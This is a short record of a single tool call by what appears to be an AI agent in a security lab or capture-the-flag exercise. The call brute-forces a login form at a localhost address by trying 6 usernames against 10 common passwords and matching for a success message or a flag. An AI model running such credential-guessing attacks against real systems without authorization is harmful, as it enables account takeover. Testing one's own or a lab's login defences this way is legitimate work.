# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"修正 max-requests 为 60 覆盖 6x10 组合重试","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"username\":\"{{params(u)}}\",\"password\":\"{{params(p)}}\"}","content-type":"application/json","fuzztag":true,"max-requests":60,"method":"POST","regexp-match":"Login successful|userID|flag","url":"http://127.0.0.1:5003/login","variables":{"p":["admin","password","123456","admin123","medguard","doctor","nurse","prescription","letmein","12345678"],"u":["admin","doctor","nurse","user","test","medguard"]}},"identifier":"login_bruteforce_retry"}
```

